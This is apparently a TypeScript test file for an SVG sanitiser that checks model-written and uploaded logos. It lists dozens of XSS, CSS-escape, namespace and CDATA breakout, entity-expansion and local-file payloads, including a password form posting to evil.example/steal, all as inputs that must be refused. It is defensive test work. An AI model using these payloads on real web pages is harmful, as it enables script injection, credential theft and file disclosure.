// `checkedSvg` is the one gate for every SVG a model writes, every uploaded logo and every adopted
// one, and its result is inlined as HTML by the logo components. Attacks that got past the old
// regex (and others) must be refused; real logos, F13 drawings, stylised marks and animations as
// the model wrote them in a real run must still pass.
import { mkdtempSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { Resvg } from '@resvg/resvg-js';
import { describe, expect, it, vi } from 'vitest';
import { CAPTURE_DIR, EXISTING, LOGO_ID, WEBSITE_ID } from '#lib/existing-fixture.ts';

vi.mock('$app/env/private', () => ({ GEMINI_API_KEY: undefined, ANTHROPIC_API_KEY: undefined, GEMINI_MODEL: undefined, ESPRESSO_API_KEY: undefined }));

const { animate, boundedPng, checkedSvg } = await import('./logo.ts');

const NS = 'xmlns="http://www.w3.org/2000/svg"';
const R = '<rect width="9" height="9"/>';
const svg = (inner: string, attributes = '') => `<svg ${NS}${attributes}>${inner}</svg>`;

const refused: Record<string, string> = {
	'a script': svg(`<script>alert(1)</script>${R}`),
	'a script in capitals': svg(`<SCRIPT>alert(1)</SCRIPT>${R}`),
	'a prefixed script': svg(`<s:script>alert(document.domain)</s:script><set attributeName="fill" to="#00f"/>${R}`, ' xmlns:s="http://www.w3.org/2000/svg"'),
	'an event attribute': svg('<rect width="9" height="9" onclick="alert(1)"/>'),
	'an event attribute in mixed case': svg('<rect width="9" height="9" OnLoad="alert(1)"/>'),
	'an event attribute with a namespace': svg('<rect width="9" height="9" x:onclick="alert(1)"/>', ' xmlns:x="http://example.com/x"'),
	'an iframe in desc (an HTML integration point)': svg(`<desc><iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"/></desc>${R}`),
	'an iframe in title': svg(`<title><iframe srcdoc="x"/></title>${R}`),
	'an img that breaks out of SVG in HTML': svg(`<img src="#x" alt="x"/>${R}`),
	'the HTML namespace': svg(`<g xmlns="http://www.w3.org/1999/xhtml"><iframe srcdoc="x"/></g>`),
	'the HTML namespace on a prefix': svg(`<h:iframe srcdoc="x"/>${R}`, ' xmlns:h="http://www.w3.org/1999/xhtml"'),
	'the HTML namespace written with references': svg(`<h:p/>${R}`, ' xmlns:h="http&#58;//www.w3.org/1999/xhtml"'),
	'set to a javascript: link': svg(`<a href="#x"><set attributeName="href" to="javascript:alert(1)"/>${R}</a>`),
	'animate on xlink:href': svg(`<a href="#x"><animate attributeName="xlink:href" values="https://evil.example/"/>${R}</a>`),
	'animate on an event attribute': svg(`<rect width="9" height="9"><set attributeName="onclick" to="alert(1)"/></rect>`),
	'animate with a javascript: value': svg(`<a href="#x"><animate attributeName="title" values="java&#x09;script:alert(1)"/>${R}</a>`),
	'an outside link': svg(`<a href="https://evil.example/">${R}</a>`),
	'a javascript: link written with references': svg(`<a href="&#106;avascript:alert(1)">${R}</a>`),
	'use with an outside reference': svg('<use href="https://evil.example/s.svg#a"/>'),
	'an image with an outside address': svg('<image href="https://evil.example/x.png" width="9" height="9"/>'),
	'a data: image': svg('<image href="data:image/png;base64,AAAA" width="9" height="9"/>'),
	'url( with a CSS escape': svg(`<style>rect{fill:\\75 rl(https://evil.example/x.svg#a)}</style>${R}`),
	'url( with a reference': svg(`<style>rect{background:&#117;rl(https://evil.example/x.png)}</style>${R}`),
	'@import with a reference': svg(`<style>&#64;import "https://evil.example/x.css";</style>${R}`),
	'@import with a CSS escape': svg(`<style>@\\69mport "https://evil.example/x.css";</style>${R}`),
	'@import in CDATA': svg(`<style><![CDATA[@import "https://evil.example/x.css";]]></style>${R}`),
	'image-set': svg(`<style>rect{background-image:image-set("https://evil.example/x.png" 1x)}</style>${R}`),
	'expression(': svg(`<rect width="9" height="9" style="width:expression(alert(1))"/>`),
	'url( in a presentation attribute': svg('<rect width="9" height="9" fill="url(https://evil.example/p.svg#g)"/>'),
	'url( in a style attribute, escaped': svg('<rect width="9" height="9" style="fill:u\\rl(//evil.example/a)"/>'),
	'url( in an animation': svg('<rect width="9" height="9"><animate attributeName="fill" values="url(https://evil.example/p.svg#g)" dur="1s"/></rect>'),
	'a tag hidden behind an HTML comment trick': svg(`<!--><img src="#x" alt="--">${R}`),
	'a processing instruction': svg(`<?xml-stylesheet href="https://evil.example/x.css"?>${R}`),
	'a doctype inside': svg(`<!DOCTYPE svg>${R}`),
	'an undeclared entity': svg(`<text>&nbsp;</text>${R}`),
	'billion laughs (the doctype falls away, the entity stays unknown)': `<!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>${svg('<text>&c;</text>')}`,
	'an embed': svg(`<embed src="#x"/>${R}`),
	'an object': svg(`<object data="https://evil.example/"/>${R}`)
};

describe('checkedSvg refuses', () => {
	for (const [name, text] of Object.entries(refused))
		it(name, () => expect(() => checkedSvg(text, 'logo')).toThrow(/contained scripts or external references|broken SVG/));

	it('a file over 5 MB', () => {
		const big = svg(`<path d="M0 0${' L1 1'.repeat(1_100_000)}"/>`);
		expect(() => checkedSvg(big, 'logo')).toThrow(/too large/);
	});

	it('names what it found', () => {
		expect(() => checkedSvg(refused['a prefixed script'], 'logo')).toThrow(/<s:script>/);
		expect(() => checkedSvg(refused['url( with a CSS escape'], 'logo')).toThrow(/url\(/);
	});
});

// From a real run with gemini-4-neon on the voice page (Kettle, a water app).
const MARK = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">
  <path d="M 32 6 L 16.5 30.5 A 18 18 0 1 0 47.5 30.5 Z" fill="#1C7ED6"/>
  <path d="M 21 41.5 A 11 11 0 0 0 26.5 49.5" fill="none" stroke="#FFFFFF" stroke-width="4" stroke-linecap="round"/>
  <circle cx="22" cy="34.5" r="2" fill="#FFFFFF"/>
</svg>`;
const ANIMATED = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">
  <style>
    .fill-rise { transform-box: fill-box; transform-origin: 50% 100%; animation: dropletFill 4.8s cubic-bezier(0.35, 0, 0.25, 1) infinite; }
    @keyframes dropletFill { 0% { transform: translateY(100%); opacity: 1; } 58%, 80% { transform: translateY(0%); } 100% { transform: translateY(100%); } }
    @media (prefers-reduced-motion: reduce) { .fill-rise { animation: none; transform: none; opacity: 1; } }
  </style>
  <defs><clipPath id="droplet-clip"><path d="M 32 6 L 16.5 30.5 A 18 18 0 1 0 47.5 30.5 Z"/></clipPath></defs>
  <path class="droplet-base" d="M 32 6 L 16.5 30.5 A 18 18 0 1 0 47.5 30.5 Z" fill="#1C7ED6" opacity="0.2"/>
  <g clip-path="url(#droplet-clip)"><g class="fill-rise"><path d="M 0 3 Q 8 0.5 16 3 T 32 3 L 96 62 L 0 62 Z" fill="#1C7ED6"/></g></g>
</svg>`;
// What Illustrator and Inkscape leave in a logo file.
const EDITOR = `<svg version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:i="http://ns.adobe.com/AdobeIllustrator/10.0/" xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd" xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" x="0px" y="0px" viewBox="0 0 100 100" xml:space="preserve">
<!-- Generator: Adobe Illustrator 24.0.0, SVG Export Plug-In . SVG Version: 6.00 Build 0)  -->
<style type="text/css"><![CDATA[ .st0{fill:#B4472B;} .st1{fill:url(#grad);} ]]></style>
<sodipodi:namedview id="base" pagecolor="#ffffff"/>
<metadata><rdf:RDF><rdf:Description rdf:about=""/></rdf:RDF></metadata>
<switch><foreignObject requiredExtensions="http://ns.adobe.com/AdobeIllustrator/10.0/" x="0" y="0" width="1" height="1"><i:pgfRef xlink:href="#adobe_illustrator_pgf"/></foreignObject>
<g i:extraneous="self"><linearGradient id="grad"><stop offset="0" style="stop-color:#000"/></linearGradient>
<path class="st0" d="M10 10h80v80H10z"/><use xlink:href="#p" data-name="copy"/><text x="5" y="20" font-family="'Fraunces', serif">Lumen &amp; Rye</text></g></switch>
</svg>`;

describe('a file on the server\'s disk', () => {
	// A red square, as a PNG file next to nothing the SVG should be able to reach.
	const dir = mkdtempSync(path.join(tmpdir(), 'bbh-disk-'));
	const secret = path.join(dir, 'secret.png');
	writeFileSync(secret, new Resvg(`<svg ${NS} width="8" height="8"><rect width="8" height="8" fill="#ff0000"/></svg>`).render().asPng());
	const red = (png: Buffer) => {
		const { pixels } = new Resvg(`<svg ${NS} width="8" height="8"><image href="data:image/png;base64,${png.toString('base64')}" width="8" height="8"/></svg>`).render();
		return pixels[0] > 200 && pixels[1] < 50;
	};
	const reaching = [
		svg(`<image href="${secret}" width="64" height="64"/>`, ' viewBox="0 0 64 64"'),
		svg(`<image href="file://${secret}" width="64" height="64"/>`, ' viewBox="0 0 64 64"'),
		svg(`<image xlink:href="secret.png" width="64" height="64"/>`, ' xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 64 64"')
	];

	it('would be drawn by resvg as it comes, so the check must stop it first', () => {
		const drawn = new Resvg(reaching[0], { fitTo: { mode: 'width', value: 8 } }).render().asPng();
		expect(red(Buffer.from(drawn))).toBe(true);
	});

	it('is refused by checkedSvg, with or without rasters, and by the animator before any render', async () => {
		for (const text of reaching) {
			expect(() => checkedSvg(text, 'logo')).toThrow(/external references/);
			expect(() => checkedSvg(text, 'logo', { rasters: true })).toThrow(/external references/);
			await expect(animate(text, 'spin')).rejects.toThrow(/external references/);
		}
	});

	it('a raster inside the file passes only where the caller asks for it, and never an SVG inside', () => {
		const data = `data:image/png;base64,${readFileSync(secret).toString('base64')}`;
		const wrapped = svg(`<image href="${data}" width="64" height="64"/>`, ' viewBox="0 0 64 64"');
		expect(() => checkedSvg(wrapped, 'logo')).toThrow(/external references/);
		expect(checkedSvg(wrapped, 'logo', { rasters: true })).toBe(wrapped);
		const nested = svg(`<image href="data:image/svg+xml;base64,${Buffer.from(refused['a script']).toString('base64')}" width="9" height="9"/>`);
		expect(() => checkedSvg(nested, 'logo', { rasters: true })).toThrow(/external references/);
		expect(() => checkedSvg(svg(`<a href="${data}">${R}</a>`), 'logo', { rasters: true })).toThrow(/external references/);
	});
});

describe('checkedSvg passes', () => {
	// The existing fixture's ids change with every rebuild, so its SVGs are found, not named.
	const svgsIn = (folder: string) =>
		readdirSync(folder)
			.filter((name) => name.endsWith('.svg'))
			.map((name) => `${folder}/${name}`);
	const files = [
		'fixtures/fresh/logo-1.svg',
		...svgsIn(`${EXISTING}/sources/${WEBSITE_ID}/logos`),
		...svgsIn(`${EXISTING}/sources/${LOGO_ID}`),
		...svgsIn(`${CAPTURE_DIR}/assets`),
		'fixtures/site/logo.svg'
	];
	for (const file of files) it(file, () => expect(checkedSvg(readFileSync(file, 'utf8'), 'logo')).toMatch(/^<svg[\s\S]*<\/svg>$/));

	it('a stylised mark and an animation as the model wrote them, unchanged', () => {
		expect(checkedSvg(`Here it is:\n\`\`\`svg\n${MARK}\n\`\`\``, 'stylised mark')).toBe(MARK);
		expect(checkedSvg(ANIMATED, 'animation')).toBe(ANIMATED);
	});

	it("an editor's file, without its comments and its foreignObject fallback", () => {
		const clean = checkedSvg(EDITOR, 'logo');
		expect(clean).not.toMatch(/Generator|foreignObject|pgfRef|sodipodi|rdf:|i:extraneous|xmlns:i=/);
		// Written anew: editor data left out, the style sheet's CDATA as escaped text, xlink kept.
		expect(clean).toContain('<g><linearGradient id="grad">');
		expect(clean).toContain('Lumen &amp; Rye');
		expect(clean).toContain('<style type="text/css"> .st0{fill:#B4472B;} .st1{fill:url(#grad);} </style>');
		expect(clean).toContain('<use xlink:href="#p" data-name="copy"/>');
		expect(clean).toMatch(/^<svg xmlns="http:\/\/www\.w3\.org\/2000\/svg" xmlns:xlink="http:\/\/www\.w3\.org\/1999\/xlink" version="1.1"/);
	});
});

// The re-test's proven input (v-security item 1) and its variants: HTML hidden from the checker
// in another namespace and in CDATA, which an HTML parser reads as markup once a logo component
// inlines the SVG.
const BREAKOUT = {
	toggle: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><rect width="64" height="64" fill="#c33"/><p xmlns="urn:x"/><![CDATA[><details/open/ontoggle=window.__pwned=document.domain>]]></svg>`,
	form: `<svg data-ground="light" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><rect width="64" height="64" fill="#c33"/><p xmlns="urn:x"/><form xmlns="urn:x" action="https://evil.example/steal" method="post"><input xmlns="urn:x" name="password" type="password" placeholder="Your password"/></form></svg>`,
	style: `<svg data-ground="light" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><rect width="64" height="64" fill="#c33"/><p xmlns="urn:x"/><![CDATA[><style>html{background:red!important}</style>]]></svg>`,
	cdataAlone: svg(`${R}<![CDATA[><img src=x onerror=alert(1)>]]>`),
	prefixedHtml: svg(`${R}<x:form x:action="https://evil.example/"/>`, ' xmlns:x="urn:x"'),
	styleBreakout: svg(`<style><![CDATA[</style><img src=x onerror=alert(1)>]]></style>${R}`)
};

describe('markup hidden from the checker', () => {
	it('is refused: an unprefixed element in another namespace, CDATA outside a style sheet', () => {
		for (const text of [BREAKOUT.toggle, BREAKOUT.form, BREAKOUT.style, BREAKOUT.cdataAlone])
			expect(() => checkedSvg(text, 'logo')).toThrow(/contained scripts or external references/);
	});

	it('comes out harmless where it is editor data or style text: nothing but escaped text', () => {
		expect(checkedSvg(BREAKOUT.prefixedHtml, 'logo')).toBe(`<svg xmlns="http://www.w3.org/2000/svg">${R}</svg>`);
		expect(checkedSvg(BREAKOUT.styleBreakout, 'logo')).toBe(
			`<svg xmlns="http://www.w3.org/2000/svg"><style>&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;</style>${R}</svg>`
		);
	});
});

describe('the shape of a drawing', () => {
	it('refuses one longer than 20 to 1, in plain words', () => {
		expect(() => checkedSvg(`<svg ${NS} viewBox="0 0 1 300"><rect width="1" height="300"/></svg>`, 'logo')).toThrow(
			'The logo is 1 by 300: more than 20 times longer one way than the other, which no logo is'
		);
		expect(checkedSvg(`<svg ${NS} viewBox="0 0 200 20"><rect width="200" height="20"/></svg>`, 'logo')).toContain('viewBox');
	});

	it('renders with the longer side at the size asked for', () => {
		const image = boundedPng(`<svg ${NS} viewBox="0 0 10 100"><rect width="10" height="100"/></svg>`, 64);
		expect([image.readUInt32BE(16), image.readUInt32BE(20)]).toEqual([6, 64]);
		const wide = boundedPng(`<svg ${NS} viewBox="0 0 100 10"><rect width="100" height="10"/></svg>`, 64);
		expect([wide.readUInt32BE(16), wide.readUInt32BE(20)]).toEqual([64, 6]);
	});
});
